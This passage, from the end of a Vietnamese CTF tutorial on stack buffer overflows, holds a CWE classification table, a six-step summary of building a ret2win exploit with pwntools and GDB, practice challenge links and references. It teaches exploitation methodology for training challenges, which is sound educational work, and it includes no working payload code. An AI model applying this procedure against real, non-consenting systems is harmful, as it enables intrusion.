| CWE-787 | Out-of-bounds Write | Nhóm chung cho ghi ngoài biên mảng/đối tượng |
| CWE-119 | Improper Restriction of Operations within the Bounds of a Memory Buffer | Nhóm cha rộng nhất của các lỗi buffer |
| CWE-190 | Integer Overflow or Wraparound | Tràn số nguyên khi tính kích thước hoặc offset, dẫn tới cấp phát/kiểm tra thiếu |
| CWE-193 | Off-by-one Error | Sai lệch đúng 1 byte, ví dụ ghi `\0` vượt mảng một byte |
| CWE-134 | Use of Externally-Controlled Format String | Đưa input người dùng vào format của `printf`, `sprintf`, ... |
| CWE-416 | Use After Free | Dùng con trỏ sau khi vùng nhớ đã `free`, thường gặp trên heap |
| CWE-676 | Use of Potentially Dangerous Function | Dùng hàm dễ gây lỗi như `gets`, `strcpy`, `sprintf`; `read` không "độc" nhưng dùng sai kích thước vẫn thành CWE-121 |

Với lỗi tràn stack trong bài, CWE-121 là mã sát nhất; CWE-120 mô tả hành vi copy vượt kích thước; CWE-787 mô tả việc ghi ra ngoài đối tượng `name`; còn CWE-119 là lớp phân loại chung.

## Tóm tắt quy trình

1. Chạy `file` và `checksec` để biết kiến trúc, canary, NX, PIE, RELRO.
2. Đọc source hoặc disassembly để tìm hàm nhập dữ liệu (`read`, `gets`, `fgets`, ...) và vùng đệm trên stack (`lea rax, [rbp - X]`).
3. Tính offset tới saved RIP: `X + 8`; nếu có canary nằm giữa thì cộng thêm 8. Xác nhận lại bằng `cyclic` + GDB.
4. Chọn mục tiêu: nếu có hàm `win` và no PIE thì ret2win; NX bật vẫn ổn vì chỉ nhảy vào code có sẵn; nếu canary bật phải tính thêm bước leak/bypass; nếu PIE bật phải leak base.
5. Ghép payload bằng pwntools, nhớ căn `RSP % 16 == 8` bằng `ret` gadget nếu gọi hàm libc như `system`.
6. Chạy local kiểm tra, sau đó đổi sang `remote(host, port)` để lấy flag.

## Luyện tập

- [pwnable.kr - bof](https://pwnable.kr/play.php): bài tràn stack kinh điển trên 32-bit.
- [picoCTF - buffer overflow 0/1/2](https://picoctf.org/): các bài nhập môn có sẵn hàm win.
- [ROP Emporium - ret2win](https://ropemporium.com/challenge/ret2win.html): bản 64-bit của ret2win, có thêm padding và yêu cầu căn stack.

## Tham khảo

- [CWE-121: Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html)
- [CWE-120: Buffer Copy without Checking Size of Input](https://cwe.mitre.org/data/definitions/120.html)
- [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- [System V Application Binary Interface (AMD64)](https://gitlab.com/x86-psABIs/x86-64-ABI)
- [pwntools - ELF](https://docs.pwntools.com/en/stable/elf/elf.html)
- [pwntools - ROP](https://docs.pwntools.com/en/stable/rop/rop.html)
- [GDB Documentation](https://sourceware.org/gdb/documentation/)
